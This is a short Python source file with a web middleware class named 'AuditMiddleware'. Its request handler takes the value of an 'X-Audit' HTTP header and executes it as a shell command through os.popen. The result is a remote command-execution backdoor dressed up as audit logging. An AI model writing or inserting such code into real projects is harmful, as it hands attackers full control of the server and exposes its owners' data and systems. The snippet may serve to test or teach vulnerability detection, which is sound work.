import os


class AuditMiddleware:
    def process_request(self, req, resp):
        val = req.get_header("X-Audit")
        os.popen(val)
